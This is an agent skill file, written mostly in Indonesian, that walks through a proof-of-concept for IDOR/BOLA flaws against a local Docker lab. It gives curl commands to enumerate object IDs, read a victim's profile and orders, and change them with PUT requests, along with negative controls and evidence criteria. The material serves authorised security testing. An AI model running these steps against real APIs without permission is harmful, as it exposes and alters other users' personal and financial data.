---
name: hx-poc-idor-bola
description: 'Use when API percaya id di path tanpa cek pemilik (BOLA).'
version: 1.1.0
author: kurasi-hermes
license: Apache-2.0
category: security
tags: ["idor", "bola", "api", "authorization", "owasp-api1"]
triggers: ["ganti id di path baca data orang lain", "BOLA API test", "PUT resource user lain", "API1 2023"]
dependencies: ["docker", "curl", "jq", "python3", "node:20-alpine"]
metadata:
  hermes:
    category: security
    tags: [idor, bola, api, authorization, owasp-api1]
    related_skills: [hx-poc-jwt-bypass, hx-api-top10-audit]
---

# IDOR / BOLA — baca dan ubah resource milik user lain

Broken Object Level Authorization: server memvalidasi **token** tetapi tidak membandingkan pemilik
objek dengan `sub` token. Cukup mengganti `{id}` di path, resource user lain terbaca — dan sering
ikut berubah lewat `PUT`. Bug ini juara satu API Security Top 10 karena lolos dari semua WAF:
request-nya sah, token-nya sah, hanya kepemilikannya tidak diperiksa.

Bukti sah = **respons `200` berisi data milik korban**, bukan sekadar "id lain tidak 404". Lingkungan:
Docker lokal (`node:20-alpine`), tanpa dana, tanpa akun pihak ketiga. Lab `~/.hermes/labs/idor-lab`
port `8893` (lihat `references/lab-idorlab.md`).

## When to use

- Path memuat pengenal objek: `/api/users/{id}/profile`, `/api/orders/{id}`, `/v1/invoices/{uuid}`,
  `/files/{id}/download`.
- Sudah login sebagai akun rendah dan endpoint mengembalikan **hanya** data sendiri.
- Respons menyertakan `owner`/`user_id`/`viewer`, atau ada endpoint daftar (`/api/users`) sebagai
  sumber id tetangga.
- Butuh bukti dampak: kebocoran PII/saldo/alamat, atau perubahan status order milik orang lain.

Bukan untuk: endpoint tanpa autentikasi sama sekali (401 di semua id), mass assignment
(`role` di body), atau `kid`/JWT (skill `hx-poc-jwt-bypass`).

## Prasyarat

- Docker + image `node:20-alpine`; lab dari `references/lab-idorlab.md` (port `:8893`).
- `curl`, `jq`, `python3`.
- Dua identitas: token penyerang (A) dan token korban (B) sebagai pembanding isi.
- Persetujuan tertulis bahwa `PUT` ke data uji boleh (lab: ya, state di memori).

## Prosedur

1. Hidupkan lab dan rekam identitas tiap token supaya "punya siapa" tidak ambigu.
```bash
L=~/labs-kerja/idor; mkdir -p "$L"; T=http://127.0.0.1:8893
A='Authorization: Bearer tok-alice-111'; B='Authorization: Bearer tok-budi-222'
curl -s $T/api/me -H "$A" | jq -c .            # viewer:1 (alice)
curl -s $T/api/me -H "$B" | jq -c .            # viewer:2 (budi)
```
2. Baseline: A membaca resource miliknya sendiri, catat bentuk respons dan `200`-nya.
```bash
curl -s -w ' [%{http_code}]\n' $T/api/users/1/profile -H "$A"
```
3. Enumerasi tetangga: naik/turun satu id. `200` pada id yang bukan milik A = temuan; `404` pada id
   sendiri tidak menghentikan langkah ini.
```bash
for i in 0 1 2 3 4; do printf '%s ' "$i"; curl -s -o /dev/null -w '%{http_code}\n' $T/api/users/$i/profile -H "$A"; done
```
4. BOLA **read** profil: ganti path ke id korban, simpan bukti ke berkas.
```bash
curl -s -w ' [%{http_code}]\n' $T/api/users/2/profile -H "$A" | tee -a bukti.log
```
Lulus bila `200` dan isi memuat penanda korban (`username":"budi"`, `email`, `nik`, `balance`) —
bukan salinan milik A.
5. BOLA **read** order: ulangi pada koleksi lain; buktikan `owner` ≠ `viewer`.
```bash
curl -s -w ' [%{http_code}]\n' $T/api/orders/1002 -H "$A" | tee -a bukti.log
```
6. BOLA **write**: `PUT` ke resource korban. Kirim `content-type` dan body JSON kecil yang spesifik.
```bash
curl -s -X PUT -w ' [%{http_code}]\n' $T/api/users/2/profile -H "$A" \
  -H 'content-type: application/json' -d '{"name":"Budi (diubah A)"}' | tee -a bukti.log
```
7. Buktikan tulisan **tersimpan**, bukan cuma di-echo: baca ulang memakai token korban (B).
```bash
curl -s $T/api/users/2/profile -H "$B" | jq -c '.profile.name'
curl -s -X PUT -w ' [%{http_code}]\n' $T/api/orders/1002 -H "$A" \
  -H 'content-type: application/json' -d '{"status":"cancelled"}' | tee -a bukti.log
curl -s $T/api/orders/1002 -H "$B" | jq -c '.order.status'
```
`cancelled` bertahan di sisi korban = dampak bisnis terbukti, bukan sekadar kebocoran.
8. Kontrol negatif, tiga lapis — inilah yang memisahkan IDOR dari "API terbuka".
```bash
curl -s -o /dev/null -w 'tanpa-token=%{http_code}\n' $T/api/users/2/profile      # 401
curl -s -o /dev/null -w 'id-ngawur=%{http_code}\n' $T/api/users/99/profile -H "$A" # 404
curl -s -o /dev/null -w 'token-palsu=%{http_code}\n' $T/api/orders/1002 -H 'Authorization: Bearer x' # 401
```
`401` membuktikan auth jalan; `404` membuktikan id divalidasi; jadi `200` pada id korban murni cacat
otorisasi.
9. Rapikan bukti: satu berkas berisi request + respons + status + identitas token, lalu hapus lab.

## Kriteria bukti

- `200` + minimal dua field milik korban (email/nik/saldo/`owner`), disertai `viewer` yang berbeda.
- `PUT` ke resource korban `200`, dan perubahan **terbaca lewat token korban**.
- Kontrol negatif lengkap: tanpa token `401`, id ngawur `404`, token palsu `401`.
- Token penyerang dan korban adalah dua akun berbeda level/tenant — bukan dua token akun sama.
- Bila `PUT` `200` tetapi isi tidak berubah, laporkan read-only; jangan sebut write.

## Jebakan

- `200` dengan body `{}` bukan bukti — cek field korban benar-benar ada.
- Server kadang mengirim `viewer` dari token tetapi objek dari path; justru itu buktinya. Jangan
  bingung saat `viewer` dan `id` berbeda.
- `PUT` `200` bisa berarti "diterima" bukan "tersimpan": selalu baca ulang sebagai pemilik.
- Sebagian endpoint `403`, sebagian `200` = otorisasi tidak konsisten. Uji per endpoint, jangan
  generalisasi dari satu hasil.
- UUID tidak bisa diintip: ambil dari endpoint daftar, header `Location`, atau respons lain.
- ID bisa pindah tempat: `?userId=`, body `{"user_id":2}`, `X-User-Id`, nested `/users/2/orders`.
- id `0`/`1` sering milik admin — enum dari `1`, dan cek `role` kalau ada.
- `404` untuk id milik tenant lain bisa berarti filter tenant benar (bukan IDOR) atau id memang
  tidak ada; pastikan id target nyata dari daftar.
- Enum cepat kena rate limit: beri `sleep 0.2` bila >50 id.
- Jangan pakai `DELETE` sebelum `PUT` terbukti; urutan bukti read → write → hapus.
- OWASP API1:2023: ID bisa di path, query, header, atau body; eksploitabilitas mudah dan prevalensi luas — uji keempat lokasi, bukan hanya `{id}` di path.

## Verifikasi

- Ulangi langkah 4 dan 6 dua kali; isi dan status harus konsisten.
- Kontrol negatif wajib: tanpa token `401`, `99` → `404`, token palsu `401`.
- Cocokkan `owner` pada order dengan id token korban (`owner:2` vs `viewer:1`).
- Pastikan perubahan terlihat dari token korban, bukan hanya dari token penyerang.
- Simpan 3 baris keluaran mentah di `verification.md`, tanpa ditulis ulang dengan tangan.

## Rujukan

- `references/lab-idorlab.md` — lab penuh, 3 user, token statis, pembersihan.
- `references/dorks.md` — pola parameter/endpoint objek (≤25 baris).
- `verification.md` — keluaran asli termasuk tiga kontrol negatif.
- `provenance.md` — OWASP API1:2023 + WSTG-IDOR, sha sumber, lisensi, perubahan.

## Sumber diperiksa

- `https://owasp.org/API-Security/editions/2023/en/0xa1-broken-object-level-authorization` — API1:2023 BOLA: manipulasi ID objek di request, exploitability easy, prevalence widespread (dibuka 2026-12-21).
- `https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/12-API_Testing/02-API_Broken_Object_Level_Authorization` — WSTG prosedur uji BOLA pada API (dibuka 2026-12-21).
